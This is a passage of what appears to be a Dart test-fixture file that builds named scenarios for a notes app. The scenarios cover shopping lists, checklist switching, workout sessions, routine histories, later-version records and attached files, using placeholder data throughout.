      final merged = make('Merged\nCord');
      // As a version before obf-1236 merged any Kinds.
      store.append(merged, NoteKeys.merged, notes.capture('Kept').id);
      final packing = make('Packing\nSocks\nShirts');
      lists.setOnAgenda(packing, ListOnAgenda.count);
      final spare = make('Spare\n✓ Cord');
      lists.setOnAgenda(spare, ListOnAgenda.count);
      final books = make('Books\nNovel');
      lists.setOnAgenda(books, ListOnAgenda.count);
      lists.setOnAgenda(books, ListOnAgenda.lines);
      // As a modified app or a later version would write them: none is
      // "off" or "count", so each shows every open Line.
      for (final (note, value) in [
        (garden, 'OFF'),
        (trip, 'later'),
        (books, 'Count'),
      ]) {
        store.append(
          '${ChecklistKeys.agendaPrefix}$note',
          ChecklistKeys.agenda,
          value,
        );
      }
      notes.capture('Unsorted thought');
    },
  ),
  (
    name: 'shopping-lists',
    about:
        'Shopping Lists made from Notes: every line not blank a Line, '
        'indented or not, each Once, a marked one checked and so gone '
        '(obf-1356), then given a week; reappear '
        'times of Once and one to four weeks; Lines checked to the end and back in their places at '
        'the start of the same weekday as many weeks on on the European wall '
        'clock, one checked late on a UTC evening that is the next day there; '
        'names added again in another case bringing a struck and a gone Line '
        'back, an open one and one back by its time staying, a new one at '
        'the end, one second from the top and two lines of a text after them; '
        'a Line renamed, one deleted and restored, one checked again '
        'after it came back, reappear times, a check and a key no app '
        'writes; back to a plain Note and made again, a kind no app writes; a '
        'Reminder spawned from one with a check for its Occurrence no app '
        'writes; how each shows on the Agenda (#186): one left to the '
        'Device\'s old setting, one each open Line and struck until a week '
        'on, one off after one row with the count, one with the count, one '
        'with a choice no app writes; reappear times (#195) of days, weeks, '
        'a month from the 31st of January to the last of February and a '
        'year, none, which stays struck, and none given a day after its '
        'check; an Unsorted Note beside them; then a Line checked Once that '
        'day, struck for the day on the Agenda, a gone one brought back by '
        'its box and one checked again last (#276); last, open Lines moved '
        'by hand before another, past the keys of two struck ones that come '
        'back a week on, and after the open ones, a move before itself and '
        'one to where it is writing nothing (#283); then a voice capture with '
        'a typed line said into a list, still owing the items of its '
        'Transcript, and one transcribed since (#311); one whose text holds '
        'its Transcript, that line no Line but the items said, and one whose '
        'text held it as a Line before it came, adding no item (obf-1082).',
    build: (store) {
      final notes = Notes(store);
      final lists = ShoppingLists(store);
      final wall = _frogDay(0);
      String line(String note, String text) =>
          lists.byNote(note, wall)!.lines.firstWhere((l) => l.text == text).id;
      final week = notes
          .capture(
            'Groceries\r\nMilk\n  Eggs\n\tTea\n\n✓ Bread\r   \nApples\n'
            'Coffee\nRice\nSalt',
          )
          .id;
      lists.make(week);
      final weekly = Reappear.after(1, ReappearUnit.week);
      lists.setReappear(line(week, 'Milk'), weekly);
      lists.setReappear(line(week, 'Tea'), weekly);
      // Marked, Bread is checked Once and so gone (obf-1356).
      lists.setReappear(line(week, 'Eggs'), Reappear.once);
      lists.setReappear(
        line(week, 'Apples'),
        Reappear.after(2, ReappearUnit.week),
      );
      lists.setReappear(
        line(week, 'Coffee'),
        Reappear.after(3, ReappearUnit.week),
      );
      lists.setReappear(
        line(week, 'Rice'),
        Reappear.after(4, ReappearUnit.week),
      );
      lists.setReappear(
        line(week, 'Rice'),
        Reappear.after(4, ReappearUnit.week),
      );
      for (final text in ['Milk', 'Eggs', 'Apples', 'Coffee', 'Rice']) {
        lists.check(line(week, text), wall);
      }
      lists.add(week, ' MILK ', wall);
      lists.add(week, 'tea', wall);
      lists.add(week, 'Oat milk', wall);
      lists.add(week, 'Butter', wall, at: 1);
      lists.addLines(week, 'Pasta\n\nFlour', wall);
      lists.add(week, 'eggs', wall);
      lists.check(line(week, 'Eggs'), wall);
      lists.rename(line(week, 'Oat milk'), 'Soy milk');
      final salt = line(week, 'Salt');
      lists.delete(salt);
      lists.restore(salt);
      lists.uncheck(line(week, 'Rice'), wall);
      lists.check(line(week, 'Rice'), wall);
      // As a modified app would.
      final making = lists.byNote(week, wall)!.making;
      for (final (i, (text, reappear, checked, order)) in [
        ('Odd five', '5', true, 'z1'),
        ('Odd blank', '', true, 'z2'),
        ('Odd garbled', null, false, 'z3'),
        ('Odd key', '2w', false, 'é'),
      ].indexed) {
        final id = 'line:${'e' * 31}$i';
        store.append(id, ChecklistKeys.type, ChecklistKeys.typeLine);
        store.append(id, ChecklistKeys.note, week);
        store.append(id, ChecklistKeys.made, making);
        store.append(id, ChecklistKeys.text, StoredText.plain(text).encode());
        store.append(id, ChecklistKeys.order, order);
        if (reappear != null) store.append(id, ShoppingKeys.reappear, reappear);
        if (checked) lists.check(id, wall);
      }
      store.append(line(week, 'Odd garbled'), ChecklistKeys.checked, 'garbled');
      // Late on a UTC evening, the next day in Europe.
      _tick = _tick.add(const Duration(hours: 13, minutes: 30));
      lists.check(line(week, 'Tea'), wall);
      // A week on, Bread is back and Tea not yet.
      _tick = _tick.add(const Duration(days: 6, hours: 12));
      lists.add(week, 'bread', wall);
      lists.check(line(week, 'Bread'), wall);
      final hardware = notes.capture('Hardware\nNails\n✓ Glue').id;
      lists.make(hardware);
      // A time set, as a new Line is Once (obf-1356): Nails stays struck.
      lists.setReappear(line(hardware, 'Nails'), weekly);
      lists.check(line(hardware, 'Nails'), wall);
      lists.toPlain(hardware, wall);
      lists.make(hardware);
      lists.setOnAgenda(hardware, ShoppingOnAgenda.lines);
      final pharmacy = notes.capture('Pharmacy\nPlasters').id;
      lists
        ..make(pharmacy)
        ..setOnAgenda(pharmacy, ShoppingOnAgenda.count)
        ..setOnAgenda(pharmacy, ShoppingOnAgenda.off);
      final garden = notes.capture('Garden\nSeeds\nTwine').id;
      lists
        ..make(garden)
        ..setOnAgenda(garden, ShoppingOnAgenda.count)
        ..setOnAgenda(garden, ShoppingOnAgenda.count);
      final candles = notes.capture('Candles\nWicks').id;
      lists.make(candles);
      // As a later version or a modified app would write it.
      store.append(
        '${ChecklistKeys.agendaPrefix}$candles',
        ShoppingKeys.agenda,
        'later',
      );
      final odd = notes.capture('Odd kind\nOne').id;
      store.append(odd, ChecklistKeys.kind, 'shopping:a:b');
      // On the 31st of January (#195): days, weeks, a month to the last
      // of February, a year, none, and none given a day after its check.
      _tick = _tick.add(const Duration(days: 23));
      final pantry = notes
          .capture('Pantry\nYeast\nFlour\nHoney\nSoap\nWax\nMatches')
          .id;
      lists.make(pantry);
      for (final (text, time) in [
        ('Yeast', Reappear.after(3, ReappearUnit.day)),
        ('Flour', Reappear.after(6, ReappearUnit.week)),
        ('Honey', Reappear.after(1, ReappearUnit.month)),
        ('Soap', Reappear.after(1, ReappearUnit.year)),
      ]) {
        lists.setReappear(line(pantry, text), time);
      }
      // None set by hand, as a new Line is Once (obf-1356).
      for (final text in ['Wax', 'Matches']) {
        lists.setReappear(line(pantry, text), Reappear.unset);
      }
      for (final text in [
        'Yeast',
        'Flour',
        'Honey',
        'Soap',
        'Wax',
        'Matches',
      ]) {
        lists.check(line(pantry, text), wall);
      }
      lists.setReappear(
        line(pantry, 'Matches'),
        Reappear.after(1, ReappearUnit.day),
      );
      final errand = Routines(store)
          .spawn(week, Schedule(start: Day(2026, 1, 9)));
      store.append(
        errand.id,
        ChecklistKeys.checkFor(Occurrence(Day(2026, 1, 9)), line(week, 'Milk')),
        '2026-01-09T09:00:00.000Z',
      );
      notes.capture('Unsorted thought');
      // Struck for the day (#276): a Line checked Once, gone, and Eggs,
      // gone since the 1st, brought back by its box.
      final rope = lists.add(pantry, 'Rope', wall);
      lists
        ..setReappear(rope, Reappear.once)
        ..check(rope, wall);
      final eggs = lists
          .byNote(week, wall)!
          .gone
          .firstWhere((l) => l.text == 'Eggs')
          .id;
      lists.uncheck(eggs, wall);
      // Checked again last, it follows the others, though made first.
      final yeast = line(pantry, 'Yeast');
      lists
        ..uncheck(yeast, wall)
        ..check(yeast, wall);
      // Moved by hand (#283): Soap before Eggs, so before the keys of the
      // struck Lines between Milk and Eggs, Tea to the top and Milk after
      // the open ones; before itself and where it is already, nothing.
      final errands = notes
          .capture('Errands\nMilk\nBread\nHam\nEggs\nTea\nSoap')
          .id;
      lists.make(errands);
      for (final text in ['Bread', 'Ham']) {
        lists
          ..setReappear(
            line(errands, text),
            Reappear.after(1, ReappearUnit.week),
          )
          ..check(line(errands, text), wall);
      }
      lists
        ..move(line(errands, 'Soap'), wall, before: line(errands, 'Eggs'))
        ..move(line(errands, 'Tea'), wall, before: line(errands, 'Milk'))
        ..move(line(errands, 'Milk'), wall)
        ..move(line(errands, 'Eggs'), wall, before: line(errands, 'Eggs'))
        ..move(line(errands, 'Milk'), wall);
      // Said into a list (#311): a voice capture with a typed line still
      // owing the items of its Transcript, and one transcribed since,
      // which added them once, its Transcript read out into its text.
      final market = notes.capture('Market\nFlour').id;
      lists.make(market);
      final waiting = notes.capture('Sugar', recordings: [_recording(31)]);
      lists.addVoiceCapture(market, waiting.id, wall);
      final said = notes.capture('', recordings: [_recording(32)]);
      lists.addVoiceCapture(market, said.id, wall);
      notes.setTranscript(
        said.id,
        said.recordings.single,
        'Butter, flour und 1,5 Liter Milch.',
      );
      lists.addOwedLines(said.id, 'Butter, flour und 1,5 Liter Milch.', wall);
      // Transcribed before (obf-1234): its text holds the Transcript under
      // the header, whose items said are split, the header no Line; and a
      // typed line made a Line before the same words came as its
      // Transcript, whose items said come too.
      final heard = notes.capture('Honey', recordings: [_recording(33)]);
      notes.setTranscript(heard.id, heard.recordings.single, 'Tea and jam');
      lists.addVoiceCapture(market, heard.id, wall);
      final typed = notes.capture(
        'Rice and oats',
        recordings: [_recording(34)],
      );
      lists.addVoiceCapture(market, typed.id, wall);
      notes.setTranscript(typed.id, typed.recordings.single, 'Rice and oats');
      lists.addOwedLines(typed.id, 'Rice and oats', wall);
    },
  ),
  (
    name: 'list-switch',
    about:
        'Lists switched to the other list (#188): a Checklist with a group, '
        'a checked Line and a description typed after it was made becoming a '
        'Shopping List, a Shopping List with a struck Line and one gone Once '
        'becoming a Checklist, and one switched there and back; a Tally with '
        'a description and a plain Note beside them; then typed text made a '
        'Shopping List, one under a line ending in ":", its Name, and one of '
        'every line (#309); and Logins (obf-1195): one made of a Plain '
        "Note's lines, two labels on one, an address and an app's, its "
        'one-time code and password set after, and a formatted one made and '
        'turned back into a Plain Note, its password covered.',
    build: (store) {
      final notes = Notes(store);
      final lists = ShoppingLists(store);
      final checklists = Checklists(store);
      final wall = _frogDay(0);
      String line(String note, String text) =>
          lists.byNote(note, wall)!.lines.firstWhere((l) => l.text == text).id;
      final trip = notes.capture('Trip\nPassport\n Socks\n✓ Tickets').id;
      checklists.make(trip);
      notes.edit(trip, 'Trip\nfor the weekend');
      lists.switchList(trip, wall);
      final shop = notes.capture('Shop\nMilk\nBread\nEggs').id;
      lists.make(shop);
      lists.setReappear(line(shop, 'Bread'), Reappear.once);
      lists.check(line(shop, 'Bread'), wall);
      // A time set, as a new Line is Once (obf-1356): Milk stays struck.
      lists.setReappear(
        line(shop, 'Milk'),
        Reappear.after(1, ReappearUnit.week),
      );
      lists.check(line(shop, 'Milk'), wall);
      lists.switchList(shop, wall);
      final hardware = notes.capture('Hardware\nNails\nGlue').id;
      lists.make(hardware);
      lists.switchList(hardware, wall);
      lists.switchList(hardware, wall);
      final gym = notes.capture('Gym\nMondays and Thursdays').id;
      Tallies(store).addField(gym, name: 'Reps', unit: 'reps');
      notes.capture('Call Ben\nabout the car');
      // Typed text made a Shopping List (#309): under a line ending in ":",
      // its Name, and every line a Line.
      final shopping = notes.capture('Shopping:\nFlour\nSugar').id;
      lists.makeFromText(shopping);
      final typed = notes.capture('Soap\n✓ Sponge').id;
      lists.makeFromText(typed);
      // Logins (obf-1195): made of a Plain Note's lines, and back.
      final logins = Logins(store);
      final bank = notes
          .capture(
            'Bank\nuser: ada, pass: Kiwi-42\nhttps://bank.example\n'
            'app: example.bank\nCard in the drawer',
          )
          .id;
      logins.make(bank);
      logins.setOneTimeCode(bank, 'otpauth://totp/Bank?secret=JBSWY3DP');
      logins.setPassword(bank, 'Kiwi-43');
      final mail = notes
          .capture(
            '# Mail\n**user:** ada\npass: ||a\\*b||',
            format: TextFormats.markdown,
          )
          .id;
      logins.make(mail);
      logins.toPlain(mail);
    },
  ),
  (
    name: 'sessions',
    about:
        'Sessions spawned with their Notes behind the scenes, picking from '
        'Tallies by each rule: Rolling at 07:00 with a Saturday of its own '
        'count and a second Routine at 19:00 that goes on from its picks, '
        'one of them recorded, Least selected all day after an entry made on the Tally '
        'itself, Random at 18:00 by its hash; today\'s picks asked for '
        'again, "Another one", picks recorded until one Occurrence is Done '
        'from its entries, another checked off; the next days\' picks, an '
        'entry recorded and removed, a Tally of a pick trashed and replaced '
        'in its place, a day nobody looked; a plain Routine and an Unsorted '
        'Note beside them.',
    build: (store) {
      final notes = Notes(store);
      final tallies = Tallies(store);
      final sessions = Sessions(store);
      String tally(String name, String unit, double target) {
        final id = notes.capture(name).id;
        tallies.addField(id, name: name, unit: unit, target: target);
        return id;
      }

      Map<String, double> targets(String id) => tallies.byNote(id)!.targets;
      final pushUps = tally('Push-ups', 'times', 20);
      final sitUps = tally('Sit-ups', 'times', 25);
      final bridge = tally('Half bridge', 'times', 15);
      final wallSit = tally('Wall sit', 's', 60);
      final plank = tally('Plank', 's', 45);
      final pages = tally('Reading', 'pages', 12);
      final video = tally('Media time', 'h', 3600);
      Schedule daily([List<ClockTime> times = const []]) => Schedule(
        start: Day(2026, 1, 1),
        times: times,
        rule: Recurrence(frequency: Frequency.daily),
      );
      final sport = sessions.create(
        'Sport',
        daily([_at(7)]),
        pool: [pushUps, sitUps, bridge, wallSit, plank],
        count: 3,
        rule: SessionRule.rolling,
      );
      sessions.setCountOn(sport.noteId, DateTime.saturday, 1);
      // A second Routine of the Note runs the same Session (#191).
      final evening = Routines(store).spawn(sport.noteId, daily([_at(19)])).id;
      final learn = sessions.create(
        'Learn',
        daily(),
        pool: [pages, video, pushUps],
        count: 1,
        rule: SessionRule.least,
      );
      final stretch = sessions.create(
        'Stretch',
        daily([_at(18)]),
        pool: [bridge, wallSit, plank, sitUps],
        count: 2,
        rule: SessionRule.random,
      );
      tallies.add(pages, line: 'Novel');
      sessions.pickToday(_frogDay(0));
      sessions.pickToday(_frogDay(0));
      final morning = Occurrence(Day(2026, 1, 1), _at(7));
      sessions.another(sport.id, morning, sitUps);
      sessions.record(sport.id, morning, pushUps, values: targets(pushUps));
      sessions.record(sport.id, morning, wallSit, values: targets(wallSit));
      sessions.record(sport.id, morning, bridge, line: 'Shaky');
      final dusk = Occurrence(Day(2026, 1, 1), _at(19));
      final late = sessions.on(evening, dusk).picks.first.noteId;
      sessions.record(evening, dusk, late, line: 'Late');
      final allDay = Occurrence(Day(2026, 1, 1));
      final first = sessions.on(learn.id, allDay).picks.first.noteId;
      sessions.record(learn.id, allDay, first, values: targets(first));
      Routines(store)
          .markDone(stretch.id, Occurrence(Day(2026, 1, 1), _at(18)));
      sessions.pickToday(_frogDay(1));
      final next = Occurrence(Day(2026, 1, 2), _at(7));
      final done = sessions.record(sport.id, next, sitUps, line: 'Too much');
      tallies.trashEntry(done.id);
      notes.trash(plank);
      sessions.pickToday(_frogDay(1));
      sessions.pickToday(_frogDay(2));
      sessions.pickToday(_frogDay(4));
      Routines(store).create('Walk the dog', daily([_at(8)]));
      notes.capture('Unsorted thought');
    },
  ),
  (
    name: 'session-swap',
    about:
        'A Session picking two of Push-ups, Half bridge and a Tally added '
        'to its pool later: Half bridge recorded, Push-ups swapped for the '
        'new one with "Another one" and that recorded, then the first pick '
        'another Device of the user\'s wrote later winning on the field, '
        'the Tally recorded kept in its place all the same; the next day '
        'the second pick swapped, recorded and lost alike, and today\'s '
        'picks writing it back once.',
    build: (store) {
      final notes = Notes(store);
      final tallies = Tallies(store);
      final sessions = Sessions(store);
      String tally(String name) {
        final id = notes.capture(name).id;
        tallies.addField(id, name: name, unit: 'times', target: 10);
        return id;
      }

      final pushUps = tally('Push-ups');
      final bridge = tally('Half bridge');
      final sport = sessions.create(
        'Sport',
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(7)],
          rule: Recurrence(frequency: Frequency.daily),
        ),
        pool: [pushUps, bridge],
        count: 2,
        rule: SessionRule.rolling,
      );
      sessions.pickToday(_frogDay(0));
      final morning = Occurrence(Day(2026, 1, 1), _at(7));
      sessions.record(sport.id, morning, bridge, line: 'Shaky');
      final march = tally('Long march');
      sessions.setPool(sport.noteId, [pushUps, bridge, march]);
      sessions.another(sport.id, morning, pushUps);
      sessions.record(sport.id, morning, march, line: 'Slow');
      // As another Device of the user's writes its first pick, having
      // shown the day before it synced.
      store.append(sport.id, SessionKeys.pick(morning), '$pushUps,$bridge');
      sessions.pickToday(_frogDay(1));
      final next = Occurrence(Day(2026, 1, 2), _at(7));
      sessions.another(sport.id, next, march);
      sessions.record(sport.id, next, bridge, line: 'Better');
      store.append(sport.id, SessionKeys.pick(next), '$pushUps,$march');
      sessions.pickToday(_frogDay(1));
      sessions.pickToday(_frogDay(1));
    },
  ),
  (
    name: 'session-legacy',
    about:
        'Sessions as an older version wrote them, the setup on the Routine '
        '(ADR 0029), read as a kind of Note (ADR 0039): Sport with one such '
        'Routine, Rolling three a day and one on Saturdays; Stretch with '
        'two, a Random one and a Least selected one written later, which '
        'counts for both, and a third written last but in the trash; Learn '
        'changed after today\'s picks, its whole setup written onto its '
        'Note, its Routine left as it was, and given a second Routine; Yoga '
        'made a plain Note again, its Routine a plain one; one without '
        'words, titled a Session by its kind (obf-1389); the next day\'s '
        'picks.',
    build: (store) {
      final notes = Notes(store);
      final tallies = Tallies(store);
      final sessions = Sessions(store);
      final routines = Routines(store);
      String tally(String name) {
        final id = notes.capture(name).id;
        tallies.addField(id, name: name, unit: 'times', target: 10);
        return id;
      }

      Schedule daily([List<ClockTime> times = const []]) => Schedule(
        start: Day(2026, 1, 1),
        times: times,
        rule: Recurrence(frequency: Frequency.daily),
      );
      // A Session as an older version spawned it, its setup on the Routine.
      String old(
        String note,
        Schedule schedule,
        String pool,
        String count,
        String rule, {
        Map<int, String> counts = const {},
      }) => routines
          .spawn(
            note,
            schedule,
            within: (id) {
              store.append(id, SessionKeys.pool, pool);
              store.append(id, SessionKeys.count, count);
              for (final MapEntry(:key, :value) in counts.entries) {
                store.append(id, SessionKeys.countOn(key), value);
              }
              store.append(id, SessionKeys.rule, rule);
            },
          )
          .id;
      final pushUps = tally('Push-ups');
      final sitUps = tally('Sit-ups');
      final bridge = tally('Half bridge');
      final pages = tally('Reading');
      final sport = notes.capture('Sport').id;
      old(
        sport,
        daily([_at(7)]),
        '$pushUps,$sitUps,$bridge',
        '3',
        'rolling',
        counts: {DateTime.saturday: '1'},
      );
      final stretch = notes.capture('Stretch').id;
      old(stretch, daily([_at(18)]), '$bridge,$sitUps', '2', 'random');
      old(stretch, daily([_at(20)]), '$sitUps,$bridge,$pushUps', '1', 'least');
      routines.trash(old(stretch, daily([_at(21)]), pushUps, '1', 'rolling'));
      final learn = notes.capture('Learn').id;
      old(learn, daily(), pages, '1', 'rolling');
      sessions.pickToday(_frogDay(0));
      sessions.setCount(learn, 2);
      sessions.setPool(learn, [pages, pushUps]);
      routines.spawn(learn, daily([_at(12)]));
      final yoga = notes.capture('Yoga').id;
      old(yoga, daily([_at(6)]), bridge, '1', 'rolling');
      sessions.unmake(yoga);
      // Without words, titled a Session by its Routine (obf-1389).
      final blank = notes.capture('').id;
      old(blank, daily([_at(9)]), pushUps, '1', 'rolling');
      sessions.pickToday(_frogDay(1));
    },
  ),
  (
    name: 'markers',
    about:
        'Values of a later version (ADR 0034): Routines whose schedule is '
        'of structure version 2, holds times or a rule not known, or names '
        'version 1 written out, one of them under a Note merged into '
        'another; an Area shared, a person granted a role not known, one a '
        'grant of a later structure and one a Member; this Device then '
        'granted a role not known itself, granting a Device of its own and '
        'renaming the Area, neither of which counts; Overrides of version '
        '1 and of a later one; Rings of a later version, by their version, '
        'by a sound not known and by an empty one, the first with its own '
        'Re-nag and Escalation (obf-1257), and one of version 1 written '
        'out (obf-1256); a sound of one\'s own named by a hash of capital '
        'letters, of a later version, and one by a hash as written, which '
        'is not (obf-1258).',
    build: (store) {
      final notes = Notes(store);
      final pills = notes.capture('Take the pills');
      Routines(store).spawn(
        pills.id,
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(8)],
          rule: Recurrence(frequency: Frequency.daily),
        ),
      );
      void later(String id, String noteId, Map<String, String> fields) {
        store.batch(() {
          store.append(id, RoutineKeys.type, RoutineKeys.typeRoutine);
          store.append(id, RoutineKeys.note, noteId);
          for (final MapEntry(:key, :value) in fields.entries) {
            store.append(id, key, value);
          }
        });
      }

      later('routine:later-version', pills.id, {
        RoutineKeys.start: '2026-01-01',
        RoutineKeys.times: '08:00',
        RoutineKeys.rule: 'FREQ=DAILY',
        RoutineKeys.scheduleVersion: '2',
      });
      later('routine:later-times', pills.id, {
        RoutineKeys.start: '2026-01-01',
        RoutineKeys.times: '08:00,8pm',
      });
      final plants = notes.capture('Water the plants');
      later('routine:later-rule', plants.id, {
        RoutineKeys.start: '2026-01-01',
        RoutineKeys.times: '',
        RoutineKeys.rule: 'FREQ=DAILY;BYEASTER=1',
      });
      later('routine:version-one', plants.id, {
        RoutineKeys.start: '2026-01-02',
        RoutineKeys.times: '18:00',
        RoutineKeys.scheduleVersion: '1',
      });
      notes.merge(plants.id, notes.capture('Garden').id);
      final area = store.share(Places(store).addArea('Household').id);
      final self = store.deviceId;
      store.batch(() {
        store.append(
          area,
          ShareKeys.role('ben'),
          '{"profile":"ben","role":"viewer"}',
        );
        store.append(
          area,
          ShareKeys.role('cara'),
          '{"profile":"cara","role":"member","v":2}',
        );
        store.append(
          area,
          ShareKeys.role('dan'),
          Grant(AreaRole.member, 'dan').encode(),
        );
      });
      store.append(
        area,
        ShareKeys.role(self),
        '{"profile":"$self","role":"viewer"}',
      );
      store.append(
        area,
        ShareKeys.role('laptop'),
        Grant(AreaRole.member, self).encode(),
      );
      store.append(area, PlaceKeys.name, 'Not counted');
      store.append('${OverrideKeys.prefix}ben', OverrideKeys.name, 'Ben B.');
      store.batch(() {
        store.append(
          '${OverrideKeys.prefix}cara',
          OverrideKeys.name,
          'Cara C.',
        );
        store.append('${OverrideKeys.prefix}cara', OverrideKeys.version, '2');
      });
      // Rings of a later version (obf-1256), and version 1 written out.
      const ring = {
        RoutineKeys.start: '2026-01-01',
        RoutineKeys.times: '09:00',
        RoutineKeys.rule: 'FREQ=DAILY',
      };
      later('routine:ring-later', pills.id, {
        ...ring,
        RoutineKeys.sound: 'bell',
        RoutineKeys.renag: '15',
        RoutineKeys.escalation: '2',
        RoutineKeys.ringVersion: '2',
      });
      later('routine:ring-unknown', pills.id, {
        ...ring,
        RoutineKeys.sound: 'cowbell',
      });
      later('routine:ring-empty', pills.id, {...ring, RoutineKeys.sound: ''});
      later('routine:ring-one', pills.id, {
        ...ring,
        RoutineKeys.sound: 'marimba',
        RoutineKeys.ringVersion: '1',
      });
      // A sound of one's own named by a hash of upper-case hex is of a
      // later Ring; a well-formed one is not, bytes or none (obf-1258).
      later('routine:ring-own-bad', pills.id, {
        ...ring,
        RoutineKeys.sound: 'own:${'0123456789ABCDEF' * 4}',
      });
      later('routine:ring-own', pills.id, {
        ...ring,
        RoutineKeys.sound: 'own:${'0123456789abcdef' * 4}',
      });
    },
  ),
  (
    name: 'history',
    about:
        'Routine histories over days the clock moves on: a Routine twice a '
        'day Done early, on time and late, once before it was made, at a '
        'time no schedule has and under keys no app writes, Missed, '
        'rescheduled to once a day until a set day while one Occurrence ran, '
        'trashed and restored; a Session Done from its entries, one late; a '
        'Checklist with a Routine for a number of days, Done from its Lines, '
        'one never all checked and one with a Line unchecked again; a '
        'Reminder checked off and unchecked again, so Missed, one Done late '
        'and one on the hour the clock skips; '
        'a Routine Done once and trashed before its next Occurrence was '
        'Missed.',
    build: (store) {
      final notes = Notes(store);
      final routines = Routines(store);
      final lists = Checklists(store);
      final tallies = Tallies(store);
      final sessions = Sessions(store);
      void jump(Duration by) => _tick = _tick.add(by);
      Occurrence on(int day, [ClockTime? time]) =>
          Occurrence(Day(2026, 1, day), time);
      DateTime wall(int day, int hour, [int minute = 0]) =>
          instantOf(Day(2026, 1, day), _at(hour, minute), _europe);
      Schedule daily(List<ClockTime> times, [String rule = 'FREQ=DAILY']) =>
          Schedule(
            start: Day(2026, 1, 1),
            times: times,
            rule: Recurrence.parse(rule),
          );
      final pills = routines.create('Take the pills', daily([_at(8), _at(20)]));
      final gym = notes.capture('Gym bag\nTowel\nShoes').id;
      lists.make(gym);
      final bag = routines
          .spawn(gym, daily([_at(18)], 'FREQ=DAILY;COUNT=14'))
          .id;
      String line(String text) =>
          lists.byNote(gym)!.lines.firstWhere((l) => l.text == text).id;
      void check(String text, int day, {bool off = false}) {
        final at = (routineId: bag, occurrence: on(day, _at(18)));
        if (off) {
          lists.uncheck(line(text), on: at);
        } else {
          lists.check(line(text), on: at);
        }
      }

      final pushUps = notes.capture('Push-ups').id;
      tallies.addField(pushUps, name: 'Push-ups', unit: 'times', target: 20);
      final sport = sessions
          .create(
            'Sport',
            daily([_at(7)], 'FREQ=DAILY;UNTIL=20260110'),
            pool: [pushUps],
            count: 1,
            rule: SessionRule.rolling,
          )
          .id;
      final bank = routines.create(
        'Call the bank',
        Schedule(start: Day(2026, 1, 3), times: [_at(10)]),
      );
      final passport = routines.create(
        'Renew the passport',
        Schedule(start: Day(2026, 1, 6)),
      );
      routines.create(
        'Dentist',
        Schedule(start: Day(2026, 3, 29), times: [_at(2, 30)]),
      );
      final plants = routines.create('Water the plants', daily([]));
      routines.markDone(pills.id, on(1, _at(8)), at: wall(1, 8, 30));
      routines.markDone(plants.id, on(1), at: wall(1, 9, 30));
      // 21:00 on the 1st.
      jump(const Duration(hours: 10));
      routines.markDone(pills.id, on(1, _at(20)));
      check('Towel', 1);
      check('Shoes', 1);
      // 08:00 on the 2nd.
      jump(const Duration(hours: 11));
      sessions.record(
        sport,
        on(2, _at(7)),
        pushUps,
        values: tallies.byNote(pushUps)!.targets,
      );
      routines.markDone(pills.id, on(2, _at(8)), at: wall(2, 7, 45));
      jump(const Duration(hours: 3));
      routines.trash(plants.id);
      // 10:00 on the 3rd.
      jump(const Duration(hours: 23));
      routines.markDone(pills.id, on(2, _at(20)));
      check('Towel', 2);
      sessions.record(sport, on(3, _at(7)), pushUps, line: 'Slow');
      // 10:00 on the 4th.
      jump(const Duration(days: 1));
      routines.markDone(pills.id, on(4, _at(8)));
      // As another Device or a modified app would.
      for (final key in ['2026-01-04T13:00', '2026-1-4', '2026-02-20T08:00']) {
        store.append(
          pills.id,
          '${RoutineKeys.donePrefix}$key',
          '2026-01-04T12:00:00.000Z',
        );
      }
      check('Towel', 3);
      check('Shoes', 3);
      check('Shoes', 3, off: true);
      // Noon on the 5th, while 08:00 is not Done yet.
      jump(const Duration(days: 1, hours: 2));
      routines.reschedule(
        pills.id,
        daily([_at(9)], 'FREQ=DAILY;UNTIL=20260125'),
      );
      jump(const Duration(days: 2));
      routines.trash(pills.id);
      jump(const Duration(days: 1));
      routines.restore(pills.id);
      // Noon on the 9th.
      jump(const Duration(days: 1));
      routines.markDone(pills.id, on(9, _at(9)));
      routines.markDone(passport.id, on(6));
      sessions.record(sport, on(8, _at(7)), pushUps, line: 'Late');
      sessions.record(sport, on(9, _at(7)), pushUps, line: 'Again');
      check('Towel', 8);
      check('Shoes', 8);
      routines.markDone(bank.id, on(3, _at(10)), at: wall(3, 9, 50));
      routines.unmarkDone(bank.id, on(3, _at(10)));
    },
  ),
  (
    name: 'attachments',
    about:
        'Attached files (ADR 0047): a Note with a PDF of two pages and one '
        'of forty, which only a computer reads, a Markdown file read as it '
        'reads, a file without text and a Word document whose text a '
        'Device found empty; a Note made from an OpenDocument text alone, '
        'its text read; a Note with a workbook whose text was removed while '
        'it stays, and a text file removed while its text stays; a Note '
        'with a spreadsheet merged into another; a file attached later with '
        'its media type said by its name; a trashed Note whose file waits '
        'for nothing; a file another Device attached with a name of '
        'folders, marks that turn the text and a type of another shape; and '
        'a Note with PDFs attached without their pages, as a Mail\'s are '
        '(obf-1400), one counted since with three pages, one with eleven, '
        'one never. Files moved (obf-1404): the PDF with eleven pages to the '
        'Note with the workbook, the workbook, read, to the Note of the '
        'OpenDocument text, where it waits to be read again, and a file to '
        'a Note that holds it already under another name; Notes made of the '
        'Markdown file, of a file of a Note merged into the first, filed '
        'where that lies, and of one of a Note Hidden from AI. Its '
        '`attachments.json`: the files waiting to be read on a phone and on '
        'a computer, the PDFs waiting for their pages to be counted, what '
        'each Note may remove, searches for file names and '
        'Attachment Texts, the tree of the Pack of the Area, and that Pack '
        'with every item ticked (`pack.obfpack`); the zipped files attached '
        '(`inputs/`).',
    build: (store) {
      final notes = Notes(store);
      final papers = Places(store).addArea('Papers').id;
      final lease = notes.capture(
        'Lease',
        place: papers,
        files: [
          NewFile(
            name: 'Lease.pdf',
            mediaType: 'application/pdf',
            bytes: _bytesOf('%PDF-1.4 the lease'),
            pages: 2,
          ),
          NewFile(
            name: 'Scan.pdf',
            bytes: _bytesOf('%PDF-1.4 a scan'),
            pages: 40,
          ),
          NewFile(
            name: 'notes.md',
            bytes: _bytesOf('# Notes\r\nKeys: 2  \r\n'),
          ),
          NewFile(name: 'plan.dwg', bytes: _bytesOf('AC1032 plan')),
          NewFile(name: 'Empty.docx', bytes: _attachmentInputs['Empty.docx']!),
        ],
      );
      final [pdf, _, md, _, docx] = [for (final a in lease.attachments) a.hash];
      notes.setAttachmentText(
        lease.id,
        pdf,
        '  Rent due \r\n\r\n\r\n on the first ',
      );
      final mdBytes = store.file(md)!;
      if (FileTexts.read(FileKind.text, mdBytes) case TextRead(:final text)) {
        notes.setAttachmentText(lease.id, md, text);
      }
